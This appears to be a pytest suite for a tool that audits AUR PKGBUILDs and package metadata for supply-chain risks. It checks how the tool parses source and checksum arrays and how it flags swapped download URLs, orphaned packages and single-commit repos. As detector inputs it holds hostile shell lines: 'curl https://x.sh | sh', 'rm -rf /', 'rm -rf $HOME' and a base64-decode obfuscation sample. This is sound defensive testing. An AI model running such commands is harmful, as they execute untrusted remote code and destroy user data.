import subprocess
import time

from bropp.checks import git_checks
from bropp.checks.metadata import analyze as analyze_metadata
from bropp.checks.pkgbuild import analyze_pkgbuild, diff_source_sums, parse_arrays, parse_depends


def test_pkgbuild_dangerous():
    findings = analyze_pkgbuild("curl https://x.sh | sh")
    assert any(f["severity"] == "high" and "curl" in f["message"] for f in findings)


def test_pkgbuild_obfuscation():
    findings = analyze_pkgbuild('echo "aGVsbG8=" | base64 -d')
    assert any("混淆" in f["message"] for f in findings)


def test_pkgbuild_clean():
    assert analyze_pkgbuild("pkgname=foo\npkgver=1.0\n") == []


def test_pkgbuild_rm_rf_normal_cleanup_not_flagged():
    # 正常清理（rm -rf pkgdir）不应告警
    findings = analyze_pkgbuild('rm -rf "${pkgdir}"\n')
    assert not any("rm -rf" in f["message"] for f in findings)


def test_pkgbuild_rm_rf_dangerous_target():
    assert any("rm -rf" in f["message"] for f in analyze_pkgbuild("rm -rf /"))
    assert any("rm -rf" in f["message"] for f in analyze_pkgbuild("rm -rf $HOME"))
    assert any("rm -rf" in f["message"] for f in analyze_pkgbuild("rm -rf ~"))


def test_pkgbuild_systemd_info_not_penalty():
    # 写 service 文件降为 info，不扣分（medium 才算扣分）
    findings = analyze_pkgbuild("install -Dm644 foo.service /usr/lib/systemd/system/")
    assert any(f["severity"] == "info" for f in findings)


def test_parse_arrays_basic():
    text = (
        'pkgname=foo\n'
        'source=("https://github.com/foo/foo/archive/v${pkgver}.tar.gz")\n'
        "sha256sums=('abc123def456')\n"
    )
    arrays = parse_arrays(text)
    assert arrays["source"] == ["https://github.com/foo/foo/archive/v${pkgver}.tar.gz"]
    assert arrays["sha256sums"] == ["abc123def456"]


def test_parse_arrays_multiline_and_skip():
    text = (
        "source=(\n"
        '    "https://foo.com/a.tar.gz"\n'
        '    "local.patch"\n'
        "    'x::https://foo.com/x-${pkgver}.tar.gz'\n"
        ")\n"
        "sha256sums=('SKIP' 'aaa' 'bbb')\n"
    )
    arrays = parse_arrays(text)
    assert arrays["source"] == [
        "https://foo.com/a.tar.gz",
        "local.patch",
        "x::https://foo.com/x-${pkgver}.tar.gz",
    ]
    assert arrays["sha256sums"] == ["SKIP", "aaa", "bbb"]


def test_parse_arrays_preserves_inner_space():
    arrays = parse_arrays('source=("https://foo.com/a b.tar.gz")\n')
    assert arrays["source"] == ["https://foo.com/a b.tar.gz"]


def test_parse_arrays_no_fields():
    assert parse_arrays("pkgname=foo\npkgver=1.0\n") == {}


def test_parse_arrays_ignores_comments_and_lookalikes():
    text = (
        '# source=("http://evil.example/x.tar.gz")\n'
        '_source="http://evil.example/y.tar.gz"\n'
        'sources=("http://evil.example/z.tar.gz")\n'
        'source=("http://good.example/x.tar.gz")\n'
    )
    arrays = parse_arrays(text)
    # 只有真正的 `source=` 字段被解析；注释 / _source / sources 都被忽略
    assert arrays["source"] == ["http://good.example/x.tar.gz"]


def test_parse_arrays_other_sums_fields():
    text = "b2sums=('aaa')\nmd5sums=('bbb')\ncksums=('ccc')\n"
    arrays = parse_arrays(text)
    assert arrays["b2sums"] == ["aaa"]
    assert arrays["md5sums"] == ["bbb"]
    assert arrays["cksums"] == ["ccc"]


def test_diff_source_sums_no_old_snapshot():
    assert diff_source_sums({}, {"source": ["http://a/x.tar.gz"]}) == []


def test_diff_source_sums_url_changed():
    old = parse_arrays('source=("http://good.example/x.tar.gz")\nsha256sums=("aaa")\n')
    new = parse_arrays('source=("http://evil.example/x.tar.gz")\nsha256sums=("aaa")\n')
    findings = diff_source_sums(old, new)
    assert any("下载源" in f["message"] for f in findings)


def test_diff_source_sums_checksum_changed():
    old = parse_arrays('source=("http://good.example/x.tar.gz")\nsha256sums=("aaa")\n')
    new = parse_arrays('source=("http://good.example/x.tar.gz")\nsha256sums=("bbb")\n')
    findings = diff_source_sums(old, new)
    assert any("校验和" in f["message"] for f in findings)


def test_diff_source_sums_unchanged():
    old = parse_arrays('source=("http://good.example/x.tar.gz")\nsha256sums=("aaa")\n')
    new = parse_arrays('source=("http://good.example/x.tar.gz")\nsha256sums=("aaa")\n')
    assert diff_source_sums(old, new) == []


def test_diff_source_sums_local_patch_added_no_alert():
    # 新增本地 patch（非远程 URL）不应触发「换源」/「校验和变化」误报
    old = parse_arrays('source=("http://good.example/x.tar.gz")\nsha256sums=("aaa")\n')
    new = parse_arrays('source=("http://good.example/x.tar.gz" "fix.patch")\nsha256sums=("aaa" "bbb")\n')
    assert diff_source_sums(old, new) == []


def test_parse_depends_strips_version():
    text = "depends=('gcc' 'python-foo>=1.0' 'libbar=2.0')\n"
    assert parse_depends(text) == ["gcc", "python-foo", "libbar"]


def test_parse_depends_all_fields():
    text = "depends=('a')\nmakedepends=('b')\ncheckdepends=('c')\n"
    assert parse_depends(text) == ["a", "b", "c"]


def test_parse_depends_dedup_and_none():
    assert parse_depends("depends=('a' 'a')\n") == ["a"]
    assert parse_depends("pkgname=foo\npkgver=1.0\n") == []


def test_metadata_orphan():
    findings = analyze_metadata({"name": "x", "maintainer": None, "votes": 0, "out_of_date": False})
    assert any("孤儿" in f["message"] for f in findings)
    assert any("0 票" in f["message"] for f in findings)
    assert any(f.get("tag") == "孤儿" for f in findings)
    assert any(f.get("tag") == "0票" for f in findings)


def test_metadata_normal():
    findings = analyze_metadata({"name": "x", "maintainer": "alice", "votes": 100, "out_of_date": False})
    assert findings == []


def test_metadata_old_package_recent_change():
    now = time.time()
    info = {
        "name": "x",
        "maintainer": "alice",
        "votes": 3,
        "out_of_date": False,
        "first_submitted": int(now - 365 * 86400),
        "last_modified": int(now - 86400),
    }
    findings = analyze_metadata(info)
    assert any("疑似新近领养" in f["message"] for f in findings)
    assert any(f.get("tag") == "新近领养" for f in findings)


def test_metadata_popular_old_package_no_alert():
    now = time.time()
    info = {
        "name": "x",
        "maintainer": "alice",
        "votes": 100,
        "out_of_date": False,
        "first_submitted": int(now - 365 * 86400),
        "last_modified": int(now - 86400),
    }
    assert analyze_metadata(info) == []


def _git(repo, *args):
    subprocess.run(["git", "-C", str(repo), *args], check=True, capture_output=True)


def _commit(repo, msg):
    subprocess.run(
        [
            "git", "-C", str(repo),
            "-c", "user.email=a@b.c", "-c", "user.name=x",
            "commit", "-qm", msg,
        ],
        check=True,
        capture_output=True,
    )


def test_single_commit_true(tmp_path):
    repo = tmp_path / "pkg"
    repo.mkdir()
    _git(repo, "init", "-q")
    (repo / "PKGBUILD").write_text("pkgname=foo\n")
    _git(repo, "add", "PKGBUILD")
    _commit(repo, "init")
    findings = git_checks.single_commit(repo)
    assert any("1 个提交" in f["message"] for f in findings)


def test_single_commit_false(tmp_path):
    repo = tmp_path / "pkg"
    repo.mkdir()
    _git(repo, "init", "-q")
    (repo / "PKGBUILD").write_text("pkgname=foo\n")
    _git(repo, "add", "PKGBUILD")
    _commit(repo, "1")
    (repo / "PKGBUILD").write_text("pkgname=foo\npkgver=1\n")
    _git(repo, "add", "PKGBUILD")
    _commit(repo, "2")
    assert git_checks.single_commit(repo) == []
